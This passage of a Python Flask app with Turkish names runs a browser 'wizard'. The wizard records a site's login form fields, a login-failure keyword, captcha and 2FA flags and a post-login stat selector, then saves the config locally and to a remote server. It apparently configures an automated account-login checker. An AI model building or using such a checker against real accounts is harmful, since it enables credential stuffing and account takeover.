    if _wizard["aktif"]:
        return jsonify({"ok": False, "hata": "Wizard zaten calisiyor."})
    try:
        sys.path.insert(0, str(EXE_DIR()))
        import auto_core as ac
        page = ac.driver_ac("wizard")
        _wizard.update({
            "aktif": True, "page": page, "adim": 1,
            "log": [], "mevcut_url": "", "stat_ornekler": [],
            "soru": None, "soru_bekleniyor": False, "soru_cevap": None,
            "stat_soruldu": False,
            "kayit": {
                "login_url": "", "logout_url": "", "user_field": "", "pass_field": "",
                "login_btn": "", "hatali_kw": "incorrect=true", "stat_selector": "",
                "stat_url": "", "stat_url_1": "", "stat_min": "",
                "captcha_var": False, "twofa_kontrol": True,
            }
        })
        t = threading.Thread(target=_wizard_izle, daemon=True)
        t.start()
        _wlog("Wizard basladi. Tarayicida login sayfasina gidin.")
        return jsonify({"ok": True})
    except Exception as e:
        _wizard["aktif"] = False
        return jsonify({"ok": False, "hata": str(e)})


@app.route("/wizard/durum")
def wizard_durum():
    return jsonify({
        "ok": True,
        "aktif": _wizard["aktif"],
        "adim": _wizard["adim"],
        "kayit": _wizard["kayit"],
        "log": _wizard["log"][-20:],
        "mevcut_url": _wizard["mevcut_url"],
        "stat_ornekler": _wizard["stat_ornekler"],
        "soru": _wizard["soru"],
        "soru_bekleniyor": _wizard["soru_bekleniyor"],
    })


@app.route("/wizard/cevap", methods=["POST"])
def wizard_cevap():
    cevap = (request.json or {}).get("cevap", "")
    _wizard["soru_cevap"] = cevap
    return jsonify({"ok": True})


@app.route("/wizard/cevap-manuel", methods=["POST"])
def wizard_cevap_manuel():
    deger = (request.json or {}).get("deger", "").strip()
    _wizard["soru_cevap"] = deger if deger else "__atla__"
    return jsonify({"ok": True})


@app.route("/wizard/stat-sec", methods=["POST"])
def wizard_stat_sec():
    sel = (request.json or {}).get("selector", "").strip()
    _wizard["kayit"]["stat_selector"] = sel
    _wizard["adim"] = 4
    _wlog("Stat secici kaydedildi: " + sel)
    return jsonify({"ok": True})


@app.route("/wizard/logout-tamamla", methods=["POST"])
def wizard_logout_tamamla():
    try:
        logout_url = _wizard["mevcut_url"]
        _wizard["kayit"]["logout_url"] = logout_url
        _wlog("Cikis URL: " + logout_url)
    except Exception:
        pass
    _wizard["adim"] = 5
    return jsonify({"ok": True})


@app.route("/wizard/kaydet", methods=["POST"])
def wizard_kaydet():
    try:
        override = request.json or {}
        kayit = {**_wizard["kayit"], **{k: v for k, v in override.items() if v != ""}}
        mevcut_cfg = _site_config_oku()
        mevcut_cfg.update({k: v for k, v in kayit.items() if v not in ("", None)})
        # Yerel cache
        (DATA_DIR() / "site_config.json").write_text(
            json.dumps(mevcut_cfg, ensure_ascii=False, indent=2), encoding="utf-8"
        )
        # Railway'e kaydet (asıl depolama)
        kadi = _aktif_kadi_al()
        if kadi:
            _railway_site_config_yaz(mevcut_cfg, kadi)
        _wizard["adim"] = 5
        _wlog("Config kaydedildi!")
        return jsonify({"ok": True, "config": mevcut_cfg})
    except Exception as e:
        return jsonify({"ok": False, "hata": str(e)})


@app.route("/wizard/durdur", methods=["POST"])
def wizard_durdur():
    _wizard["aktif"] = False
    try:
        if _wizard["page"]:
            _wizard["page"].quit()
    except Exception:
        pass
    _wizard["page"] = None
    _wizard["adim"] = 0
    return jsonify({"ok": True})


#  STARTUP DEBUG
# ======================================
def _startup_debug():
    try:
        url, secret = _hc_url_oku()
        exe_dir = EXE_DIR()
        data_dir = DATA_DIR()
        config_yolu = "BULUNAMADI"
        p = data_dir / "site_config.json"
        if p.exists():
            config_yolu = str(p)
        else:
            for klasor in [exe_dir, exe_dir.parent, exe_dir.parent.parent, exe_dir.parent.parent.parent]:
                p = klasor / "site_config.json"
                if p.exists():
                    config_yolu = str(p); break
        satir = (
            f"=== HC Bot Basladi: {datetime.now()} ===\n"
            f"EXE_DIR      : {exe_dir}\n"
            f"DATA_DIR     : {data_dir}\n"
            f"Config dosya : {config_yolu}\n"
            f"HC_SERVER_URL: {url}\n"
            f"HC_SECRET    : {secret[:6]}{'*' * (len(secret)-6) if len(secret) > 6 else '***'}\n"
            f"{'='*40}\n"
        )
        try:
            (data_dir / "hc_debug.txt").write_text(satir, encoding="utf-8")
        except Exception:
            pass
    except Exception as e:
        try: (DATA_DIR() / "hc_debug.txt").write_text(f"Debug hatasi: {e}\n", encoding="utf-8")
        except: pass

_startup_debug()


@app.route("/config")
def config_bilgi():
    url, secret = _hc_url_oku()
    exe_dir = EXE_DIR()
    data_dir = DATA_DIR()
    config_yolu = "bulunamadi"
    p = data_dir / "site_config.json"
    if p.exists():
        config_yolu = str(p)
    else:
        for klasor in [exe_dir, exe_dir.parent, exe_dir.parent.parent, exe_dir.parent.parent.parent]:
            p = klasor / "site_config.json"
            if p.exists():
                config_yolu = str(p); break
    return jsonify({
        "exe_dir": str(exe_dir),
        "data_dir": str(data_dir),
        "config_dosya": config_yolu,
        "hc_url": url,
        "hc_secret": secret[:4] + "***" + secret[-2:] if len(secret) > 6 else "***",
    })


if __name__ == "__main__":
    app.run(host="127.0.0.1", port=_INSTANCE_PORT, debug=False, threaded=True, use_reloader=False)